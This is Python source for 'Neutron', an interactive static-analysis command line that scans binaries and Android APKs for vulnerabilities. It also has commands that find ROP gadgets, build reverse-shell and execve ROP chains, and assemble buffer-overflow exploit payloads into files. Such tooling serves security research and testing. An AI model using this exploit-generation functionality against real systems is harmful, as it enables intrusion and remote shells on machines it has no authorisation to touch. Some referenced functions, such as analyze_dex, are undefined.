#!/usr/bin/env python3
import cmd
import os
import argparse
import shlex
import subprocess
import glob
from rich.console import Console
from rich.table import Table
from post_analysis.source_code_mapper import SourceCodeMapper
from post_analysis.rop_gadget_finder import RopGadgetFinder

# Import the advanced pipeline function
from solver_refine import analyze_and_refine_binary

console = Console()

class NeutronCLI(cmd.Cmd):
    intro = "Welcome to Neutron - Static Analysis Framework\nType 'help' or '?' for commands.\n"
    prompt = "(neutron) "

    def __init__(self):
        super().__init__()
        self.binary_path = None
        self.source_path = None
        self.finder = None
        self.apk_dir = None
        self.dex_files = []
        self.so_files = []
        self.options = {
            "graph": False,
            "verbose": False,
            "symbols": None,
            "source": None,
            "min_severity": None
        }
        self.result = None

    def do_set(self, arg):
        """Set binary or APK file path: set binary /path/to/file"""
        args = arg.strip().split(maxsplit=1)
        if len(args) < 2:
            console.print("[red]Usage: set binary /path/to/file[/red]")
            return
        key, val = args[0].lower(), args[1].strip()
        if key == "binary":
            self.binary_path = os.path.abspath(val)  # Absolute path for clarity
            if val.endswith(".apk"):
                import shutil
                import time
                self.apk_dir = os.path.abspath("apk_extract")  # Absolute path
                shutil.rmtree(self.apk_dir, ignore_errors=True)
                try:
                    os.makedirs(self.apk_dir, exist_ok=True)
                    console.print(f"[yellow]Extracting to: {self.apk_dir}[/yellow]")
                    result = subprocess.run(
                        ["unzip", self.binary_path, "-d", self.apk_dir],
                        capture_output=True,
                        text=True,
                        check=True
                    )
                    console.print(f"[yellow]Unzip output:\n{result.stdout}[/yellow]")
                    time.sleep(0.5)  # Longer delay for sync
                    if not os.path.isdir(self.apk_dir):
                        console.print("[red]Error: apk_extract not created[/red]")
                        self.apk_dir = None
                        return
                    extracted_files = os.listdir(self.apk_dir)
                    console.print(f"[yellow]Files in {self.apk_dir}: {extracted_files}[/yellow]")
                    self.dex_files = [os.path.join(self.apk_dir, f) for f in extracted_files if f.endswith(".dex")]
                    self.so_files = [os.path.join(root, f) for root, _, files in os.walk(self.apk_dir) for f in files if f.endswith(".so")]
                    console.print(f"[green]APK set: {self.binary_path}, extracted to {self.apk_dir}[/green]")
                    console.print(f"[green]Found {len(self.dex_files)} .dex files and {len(self.so_files)} .so files[/green]")
                except subprocess.CalledProcessError as e:
                    console.print(f"[red]Error: Failed to unzip APK - {e.stderr}[/red]")
                    self.apk_dir = None
                except OSError as e:
                    console.print(f"[red]Error accessing apk_extract: {e}[/red]")
                    self.apk_dir = None
            else:
                self.finder = RopGadgetFinder(self.binary_path)
                console.print(f"[green]Binary set: {self.binary_path}[/green]")
            if os.path.isfile(self.binary_path):
                self.source_path = os.path.dirname(self.binary_path)
                console.print(f"Source directory set to: {self.source_path}")
            
    def do_options(self, arg):
        """Set analysis options: options [graph|verbose] [value]"""
        args = arg.split()
        if not args:
            console.print("Current options:", self.options)
            return
        if len(args) < 2:
            console.print("[red]Usage: options [graph|verbose] [value][/red]")
            return
        
        opt, val = args[0], args[1]
        if opt in ["graph", "verbose"]:
            self.options[opt] = val.lower() in ["true", "1", "yes"]
        else:
            console.print(f"[red]Unknown option: {opt}[/red]")
            return
        console.print(f"Set [bold]{opt}[/bold] to [green]{val}[/green]")

    def do_filter(self, arg):
        """Set minimum severity filter: filter [LOW|MEDIUM|HIGH|CRITICAL|NONE]"""
        severity_levels = {"LOW": 3, "MEDIUM": 2, "HIGH": 1, "CRITICAL": 0, "NONE": None}
        arg = arg.strip().upper()
        if arg not in severity_levels:
            console.print("[red]Usage: filter [LOW|MEDIUM|HIGH|CRITICAL|NONE][/red]")
            return
        self.options["min_severity"] = arg if arg != "NONE" else None
        console.print(f"Severity filter set to: [green]{self.options['min_severity'] or 'NONE'}[/green]")
        if self.result:
            console.print("\n[bold green]Updating displayed results with new filter...[/bold green]")
            self._print_result(self.result)

    def do_show(self, arg):
        """Show current settings or results: show [binary|options|result]"""
        if arg == "binary":
            console.print(f"Binary: [green]{self.binary_path}[/green]")
        elif arg == "options":
            console.print("Options:", self.options)
        elif arg == "result":
            if self.result:
                self._print_result(self.result)
            else:
                console.print("[yellow]No analysis result yet. Run 'analyze' first.[/yellow]")
        else:
            console.print("[red]Usage: show [binary|options|result][/red]")
    
    def do_analyze(self, arg):
        """Analyze the set binary or APK's native libraries and Dalvik bytecode"""
        if not self.binary_path:
            console.print("[red]Error: No binary or APK set. Use 'set binary /path/to/file' first.[/red]")
            return
    
        if self.apk_dir and self.so_files:
            console.print(f"\nAnalyzing native libraries in APK [green]{self.binary_path}[/green] with advanced pipeline...\n")
            all_findings = []
            analyzed_files = []
            for so in self.so_files:
                console.print(f"Analyzing native library [green]{so}[/green]")
                try:
                    self.finder = RopGadgetFinder(so)
                    result = analyze_and_refine_binary(so, self.options)
                    if isinstance(result, dict) and "findings" in result:
                        findings = result["findings"]
                    elif isinstance(result, list):
                        findings = result
                        result = {"findings": findings, "summary": {"analyzed_files": [so], "total_findings": len(findings)}}
                    else:
                        console.print(f"[red]Error: Unexpected result format from analysis of {so}[/red]")
                        result = {"findings": [], "summary": {"analyzed_files": [so], "total_findings": 0}}
                        findings = []
                    if self.source_path and findings:
                        try:
                            mapper = SourceCodeMapper(so, self.source_path)
                            result["findings"] = [mapper.enhance_finding(f) for f in findings]
                        except Exception as e:
                            console.print(f"[red]Error enhancing findings for {so}: {e}[/red]")
                    all_findings.extend(result["findings"])
                    analyzed_files.append(so)
                except Exception as e:
                    console.print(f"[red]Error analyzing {so}: {e}[/red]")
            self.result = {
                "findings": all_findings,
                "summary": {"analyzed_files": analyzed_files, "total_findings": len(all_findings)}
            }
        elif self.apk_dir and self.dex_files:
            console.print(f"\nAnalyzing Dalvik bytecode in APK [green]{self.binary_path}[/green] with advanced pipeline...\n")
            all_findings = []
            analyzed_files = []
            for dex in self.dex_files:
                console.print(f"Analyzing Dalvik file [green]{dex}[/green]")
                try:
                    result = analyze_dex(dex, self.options)
                    if isinstance(result, dict) and "findings" in result:
                        findings = result["findings"]
                    elif isinstance(result, list):
                        findings = result
                        result = {"findings": findings, "summary": {"analyzed_files": [dex], "total_findings": len(findings)}}
                    else:
                        console.print(f"[red]Error: Unexpected result format from analysis of {dex}[/red]")
                        result = {"findings": [], "summary": {"analyzed_files": [dex], "total_findings": 0}}
                        findings = []
                    all_findings.extend(result["findings"])
                    analyzed_files.append(dex)
                except Exception as e:
                    console.print(f"[red]Error analyzing {dex}: {e}[/red]")
            self.result = {
                "findings": all_findings,
                "summary": {"analyzed_files": analyzed_files, "total_findings": len(all_findings)}
            }
        else:
            console.print(f"\nAnalyzing binary [green]{self.binary_path}[/green] with advanced pipeline...\n")
            self.result = analyze_and_refine_binary(self.binary_path, self.options)
            if isinstance(self.result, dict) and "findings" in self.result:
                findings = self.result["findings"]
            elif isinstance(self.result, list):
                findings = self.result
                self.result = {"findings": findings, "summary": {"analyzed_files": [self.binary_path], "total_findings": len(findings)}}
            else:
                console.print("[red]Error: Unexpected result format from analysis.[/red]")
                self.result = {"findings": [], "summary": {"analyzed_files": [self.binary_path], "total_findings": 0}}
                findings = []
            if self.source_path and findings:
                try:
                    mapper = SourceCodeMapper(self.binary_path, self.source_path)
                    self.result["findings"] = [mapper.enhance_finding(f) for f in findings]
                except Exception as e:
                    console.print(f"[red]Error enhancing findings with source info: {e}[/red]")
    
        console.print("[bold green]Analysis Complete![/bold green]")
        self._print_result(self.result)
        if self.options["graph"]:
            console.print("Generating graph (optional)...")
            try:
                generate_graph(self.result)
                console.print("[green]Graph saved as vuln_graph.png[/green]")
            except NameError:
                console.print("[yellow]Graph generation not implemented yet.[/yellow]")
            except Exception as e:
                console.print(f"[red]Error generating graph: {e}[/red]")
    
         
    def do_smali(self, arg):
        """Analyze Smali code from APK's .dex files"""
        if not self.apk_dir or not self.dex_files:
            console.print("[red]Error: Set an APK first with 'set binary /path/to/apk'[/red]")
            return
        console.print(f"\nAnalyzing Smali code from APK [green]{self.binary_path}[/green]...")
        try:
            subprocess.run(["apktool", "d", self.binary_path, "-f", "-o", "apk_smali"], check=True)
            smali_files = glob.glob("apk_smali/smali/**/*.smali", recursive=True)
            vulns = self.analyze_smali(smali_files)
            self.result = {"findings": vulns, "summary": {"analyzed_files": smali_files, "total_findings": len(vulns)}}
            self._print_result(self.result)
        except subprocess.CalledProcessError:
            console.print("[red]Error: Failed to decompile APK. Ensure 'apktool' is installed.[/red]")

    def do_manifest(self, arg):
        """Analyze AndroidManifest.xml from APK"""
        if not self.apk_dir:
            console.print("[red]Error: Set an APK first with 'set binary /path/to/apk'[/red]")
            return
        manifest_dir = "apk_smali"
        manifest = os.path.join(manifest_dir, "AndroidManifest.xml")
        if not os.path.exists(manifest):
            console.print(f"[red]Error: AndroidManifest.xml not found in {manifest_dir}. Run 'smali' first to decompile.[/red]")
            return
        console.print(f"\nAnalyzing manifest from APK [green]{self.binary_path}[/green]...")
        from xml.etree import ElementTree as ET
        try:
            tree = ET.parse(manifest)
            vulns = self.analyze_manifest(tree)
            self.result = {"findings": vulns, "summary": {"analyzed_files": [manifest], "total_findings": len(vulns)}}
            self._print_result(self.result)
        except ET.ParseError as e:
            console.print(f"[red]Error: Failed to parse AndroidManifest.xml - {e}[/red]") 

    def analyze_smali(self, smali_files):
        vulns = []
        for f in smali_files:
            with open(f, "r") as sf:
                content = sf.read()
                if "invoke-virtual" in content and "Ljava/lang/Runtime;->exec" in content:
                    vulns.append({
                        "file": f,
                        "function": "Runtime.exec",
                        "address": "-",
                        "severity": "HIGH",
                        "message": "Potential command injection via Runtime.exec",
                        "vulnerability": "Command Injection"
                    })
                if "Landroid/os/Parcel;->read" in content:
                    vulns.append({
                        "file": f,
                        "function": "Parcel.read",
                        "address": "-",
                        "severity": "MEDIUM",
                        "message": "Potential deserialization vulnerability",
                        "vulnerability": "Deserialization"
                    })
                if "Ljava/lang/System;->loadLibrary" in content:
                    vulns.append({
                        "file": f,
                        "function": "System.loadLibrary",
                        "address": "-",
                        "severity": "MEDIUM",
                        "message": "Loads native library - check .so for vulnerabilities",
                        "vulnerability": "Native Code Dependency"
                    })
                if "invoke-static" in content and "strcmp" in content:
                    vulns.append({
                        "file": f,
                        "function": "Native strcmp",
                        "address": "-",
                        "severity": "LOW",
                        "message": "Native string comparison - potential tampering check",
                        "vulnerability": "Anti-Tampering"
                    })
        return vulns
    
   
    def analyze_manifest(self, tree):
        """Check AndroidManifest.xml for common issues"""
        vulns = []
        for elem in tree.findall(".//*[@exported='true']", namespaces={"": "http://schemas.android.com/apk/res/android"}):
            if "permission" not in elem.attrib:
                tag = elem.tag.split("}")[-1]  # Strip namespace
                vulns.append({
                    "file": "AndroidManifest.xml",
                    "function": tag,
                    "address": "-",
                    "severity": "MEDIUM",
                    "message": f"Exported {tag} without permission restriction",
                    "vulnerability": "Component Exposure"
                })
        return vulns

    def do_details(self, arg):
        """Show detailed information about a specific finding."""
        color_map = {"CRITICAL": "red", "HIGH": "yellow", "MEDIUM": "blue", "LOW": "green"}
        if not self.result or "findings" not in self.result:
            console.print("[yellow]No analysis results available. Run 'analyze' first.[/yellow]")
            return
    
        try:
            index = int(arg)
            findings = self.result.get("findings", [])
            if 0 <= index < len(findings):
                finding = findings[index]
                console.print(f"\n[bold cyan]Detailed Finding #{index}:[/bold cyan]")
                console.print(f"[bold]File:[/bold] {finding['file']}")
                console.print(f"[bold]Function:[/bold] {finding['function']}")
                console.print(f"[bold]Vulnerability:[/bold] {finding['vulnerability']}")
                console.print(f"[bold]Message:[/bold] {finding['message']}")
                console.print(f"[bold]Severity:[/bold] [{color_map.get(finding['severity'], 'white')}]{finding['severity']}[/]")
                console.print(f"[bold]Address:[/bold] {finding['address']}")
    
                if "source_file" in finding:
                    console.print(f"[bold]Source File:[/bold] {finding['source_file']}")
                    console.print(f"[bold]Source Line:[/bold] {finding['source_line']}")
                    console.print(f"[bold]Source Function:[/bold] {finding['source_function']}")
                    if finding.get("source_snippet"):
                        console.print(f"[bold]Source Snippet:[/bold]\n{finding['source_snippet']}")
    
                context = finding.get("context", {})
                if context.get("call_chain"):
                    console.print("\n[bold]Call Chain:[/bold]")
                    for call in context["call_chain"]:
                        console.print(f"    - {call}")
                if context.get("disassembly"):
                    console.print("\n[bold]Disassembly:[/bold]")
                    for line in context["disassembly"]:
                        console.print(f"    {line}")
            else:
                console.print(f"[red]Invalid index. Valid range: 0-{len(findings) - 1}[/red]")
        except ValueError:
            console.print("[red]Please provide a valid finding index.[/red]")

    def do_rop(self, arg):
        """Generate ROP gadgets from the binary. Usage: rop [--max-depth N] [--pattern "PATTERN"] [--export FILE]"""
        if not self.binary_path:
            console.print("[red]No binary set. Use 'set binary <path>' first.[/red]")
            return
        
        parser = argparse.ArgumentParser(prog="rop", description="ROP gadget finder")
        parser.add_argument("--max-depth", type=int, default=6, help="Max instructions before ret")
        parser.add_argument("--pattern", type=str, help="Filter by pattern (e.g., 'pop rdi')")
        parser.add_argument("--export", type=str, help="Export to file")
        try:
            args = parser.parse_args(shlex.split(arg))
        except SystemExit:
            console.print("[yellow]Invalid arguments. Usage: rop [--max-depth N] [--pattern \"PATTERN\"] [--export FILE][/yellow]")
            return
    
        self.finder.find_gadgets(max_depth=args.max_depth)
        gadgets = self.finder.gadgets
        
        if not gadgets:
            console.print("[yellow]No gadgets found.[/yellow]")
            return
    
        patterns = [args.pattern] if args.pattern else ["pop", "ret", "mov"]
        filtered = self.finder.filter_gadgets(patterns)
        
        console.print(f"[green]Found {len(gadgets)} gadgets (filtered to {len(filtered)} with {patterns})[/green]")
        table = Table(title="ROP Gadgets", show_lines=True)
        table.add_column("Address", style="cyan", width=10)
        table.add_column("Gadget", style="green", width=50, overflow="fold")
        table.add_column("Depth", style="magenta", width=6)
        
        filtered.sort(key=lambda g: (g["depth"], int(g["address"], 16)))
        for g in filtered[:20]:
            gadget_str = g["gadget"]
            if len(gadget_str) > 50:
                gadget_str = gadget_str[:47] + "..."
            table.add_row(f"0x{g['address']}", gadget_str, str(g["depth"]))
        
        console.print(table)
        if len(filtered) > 20:
            console.print(f"[yellow]... {len(filtered) - 20} more gadgets omitted.[/yellow]")
    
        if args.export:
            with open(args.export, "w") as f:
                for g in filtered:
                    f.write(f"0x{g['address']}: {g['gadget']} (depth: {g['depth']})\n")
            console.print(f"[green]Exported {len(filtered)} gadgets to {args.export}[/green]")

    def do_rop_chain(self, arg):
        """Generate ROP chains. Usage: rop_chain [--bss ADDR] [--ip IP] [--port PORT] [--shellcode HEX] [--export FILE]"""
        if not self.binary_path or not self.finder:
            console.print("[red]No binary set or finder initialized. Use 'set binary <path>' first.[/red]")
            return
        
        parser = argparse.ArgumentParser(prog="rop_chain", description="ROP chain generator")
        parser.add_argument("--bss", type=lambda x: int(x, 0), required=True, help="Writable memory address (e.g., 0x8abcd0)")
        parser.add_argument("--ip", default="127.0.0.1", help="Reverse shell IP")
        parser.add_argument("--port", type=int, default=4444, help="Reverse shell port")
        parser.add_argument("--shellcode", type=str, help="Shellcode as hex string (e.g., '\\x90\\x90\\xcc')")
        parser.add_argument("--export", type=str, help="Export chains to file")
        try:
            args = parser.parse_args(shlex.split(arg))
        except SystemExit:
            console.print("[yellow]Invalid arguments. Usage: rop_chain [--bss ADDR] [--ip IP] [--port PORT] [--shellcode HEX] [--export FILE]][/yellow]")
            return
        
        # Ensure gadgets are populated
        if not self.finder.gadgets:
            self.finder.find_gadgets(max_depth=6)
        
        # Parse shellcode
        shellcode_bytes = None
        if args.shellcode:
            try:
                shellcode_bytes = bytes.fromhex(args.shellcode.replace("\\x", ""))
            except ValueError:
                console.print("[red]Error: Invalid shellcode hex string.[/red]")
                return
        
        # Build chains
        chains = self.finder.build_chains(bss_addr=args.bss, ip=args.ip, port=args.port, shellcode=shellcode_bytes)
        
        # Display chains
        for name, chain in chains.items():
            console.print(f"\n[blue]ROP Chain: {name}[/blue]")
            if not chain:
                console.print("[yellow]Chain incomplete - missing gadgets[/yellow]")
                continue
            table = Table(show_lines=True)
            table.add_column("Address", style="cyan")
            table.add_column("Value", style="green")
            for step in chain:
                addr = f"0x{step['addr']:x}" if step["addr"] else "N/A"
                val = f"0x{step['value']:x}" if step["value"] is not None else "N/A"
                table.add_row(addr, val)
            console.print(table)
        
        # Export if requested
        if args.export:
            with open(args.export, "w") as f:
                for name, chain in chains.items():
                    f.write(f"\n# {name}\n")
                    for step in chain:
                        addr = f"0x{step['addr']:x}" if step["addr"] else "N/A"
                        val = f"0x{step['value']:x}" if step["value"] is not None else "N/A"
                        f.write(f"{addr}: {val}\n")
            console.print(f"[green]Exported chains to {args.export}[/green]")

    def do_vuln(self, arg):
        """Generate exploit payload from a vulnerability. Usage: vuln [--type TYPE] [--addr ADDR] [--chain CHAIN] [--bss ADDR] [--export FILE]"""
        if not self.binary_path or not self.finder:
            console.print("[red]No binary set or finder initialized. Use 'set binary <path>' first.[/red]")
            return
        
        parser = argparse.ArgumentParser(prog="vuln", description="Vulnerability to exploit mapper")
        parser.add_argument("--type", required=True, choices=["buffer_overflow"], help="Vulnerability type")
        parser.add_argument("--addr", type=lambda x: int(x, 0), required=True, help="Address of vuln (e.g., 0x401234)")
        parser.add_argument("--func", type=str, help="Function containing vuln (optional)")
        parser.add_argument("--chain", required=True, choices=["execve_bash", "reverse_shell", "shellcode"], help="ROP chain to use")
        parser.add_argument("--bss", type=lambda x: int(x, 0), required=True, help="Writable memory address")
        parser.add_argument("--ip", default="127.0.0.1", help="Reverse shell IP")
        parser.add_argument("--port", type=int, default=4444, help="Reverse shell port")
        parser.add_argument("--shellcode", type=str, help="Shellcode as hex string")
        parser.add_argument("--export", type=str, help="Export payload to file")
        try:
            args = parser.parse_args(shlex.split(arg))
        except SystemExit:
            console.print("[yellow]Invalid arguments. Usage: vuln [--type TYPE] [--addr ADDR] [--chain CHAIN] [--bss ADDR] [--export FILE]][/yellow]")
            return
        
        # Ensure gadgets are populated
        if not self.finder.gadgets:
            self.finder.find_gadgets(max_depth=6)
        
        # Parse shellcode
        shellcode_bytes = None
        if args.shellcode:
            try:
                shellcode_bytes = bytes.fromhex(args.shellcode.replace("\\x", ""))
            except ValueError:
                console.print("[red]Error: Invalid shellcode hex string.[/red]")
                return
        
        # Build the requested ROP chain
        chains = self.finder.build_chains(bss_addr=args.bss, ip=args.ip, port=args.port, shellcode=shellcode_bytes)
        chain = chains.get(args.chain)
        if not chain or any(step["addr"] is None for step in chain):
            console.print(f"[yellow]Warning: {args.chain} chain incomplete - missing gadgets[/yellow]")
            return
        
        # Calculate offset (placeholder)
        offset = self.finder.calculate_offset(args.addr, args.type, args.func)
        if offset is None:
            console.print("[red]Error: Could not calculate offset.[/red]")
            return
        
        # Build payload
        import struct
        payload = b"A" * offset
        for step in chain:
            if step["addr"]:
                payload += struct.pack("<Q", step["addr"])
        
        console.print(f"[blue]Exploit Payload for {args.type} at {hex(args.addr)}[/blue]")
        console.print(f"Offset: {offset} bytes")
        console.print(f"Payload (hex): {payload.hex()}")
        console.print(f"Length: {len(payload)} bytes")
        
        if args.export:
            with open(args.export, "wb") as f:
                f.write(payload)
            console.print(f"[green]Exported payload to {args.export}[/green]")

    def do_exit(self, arg):
        """Exit the CLI"""
        console.print("[cyan]Exiting Neutron CLI. Goodbye![/cyan]")
        return True

    # Helper Methods (unchanged)
    def _print_result(self, result):
        severity_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
        color_map = {"CRITICAL": "red", "HIGH": "yellow", "MEDIUM": "blue", "LOW": "green"}
        
        findings = result.get("findings", [])
        if self.options["min_severity"]:
            min_level = severity_order[self.options["min_severity"]]
            findings = [f for f in findings if severity_order.get(f["severity"], 4) <= min_level]
        
        findings.sort(key=lambda x: (severity_order.get(x["severity"], 4), x.get("line", 0)))
        
        table = Table(title="Vulnerability Findings", show_header=True, header_style="bold magenta")
        table.add_column("#", justify="right")
        table.add_column("File", style="cyan")
        table.add_column("Function", style="green")
        table.add_column("Address", justify="right")
        table.add_column("Severity", style="white")
        table.add_column("Message", overflow="fold")

        all_findings = result.get("findings", [])
        for local_idx, fobj in enumerate(findings):
            global_idx = all_findings.index(fobj)
            sev = fobj["severity"]
            color = color_map.get(sev, "white")
            table.add_row(
                str(global_idx),
                fobj.get("file", "N/A"),
                fobj.get("function", "N/A"),
                str(fobj.get("address", "-")),
                f"[{color}]{sev}[/{color}]",
                fobj.get("message", "")
            )
        console.print(table)

        summary = result.get("summary", {})
        console.print(f"\n[bold]Analyzed Files:[/bold] {', '.join(summary.get('analyzed_files', []))}")
        console.print(f"[bold]Total Findings:[/bold] {summary.get('total_findings', 0)} (unfiltered)")

    def _print_finding_detail(self, finding, idx):
        console.print(f"\n[bold cyan]Details for Finding #{idx}[/bold cyan]")
        console.print(f"[bold]File:[/bold] {finding.get('file','N/A')}")
        console.print(f"[bold]Function:[/bold] {finding.get('function','N/A')}")
        console.print(f"[bold]Line:[/bold] {finding.get('line','-')}")
        console.print(f"[bold]Severity:[/bold] {finding.get('severity','N/A')}")
        console.print(f"[bold]Message:[/bold] {finding.get('message','(none)')}")
        
        if "pointer_offsets" in finding:
            console.print(f"[bold blue]Pointer Offsets:[/bold blue] {finding['pointer_offsets']}")
        if "call_chain" in finding:
            console.print("[bold blue]Call Chain:[/bold blue]")
            for c in finding["call_chain"]:
                console.print(f"  -> {c}")
        console.print("[bold green]\nEnd of Detail.[/bold green]")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Neutron CLI (non-interactive mode)")
    parser.add_argument("--binary", help="Path to binary file")
    parser.add_argument("--graph", action="store_true", help="Generate CFG graph if findings exist")
    parser.add_argument("--filter", choices=["LOW","MEDIUM","HIGH","CRITICAL"], help="Minimum severity filter")
    args = parser.parse_args()
    
    if args.binary:
        cli = NeutronCLI()
        cli.binary_path = args.binary
        cli.options["graph"] = args.graph
        if args.filter:
            cli.options["min_severity"] = args.filter
        cli.do_analyze("")
    else:
        NeutronCLI().cmdloop()
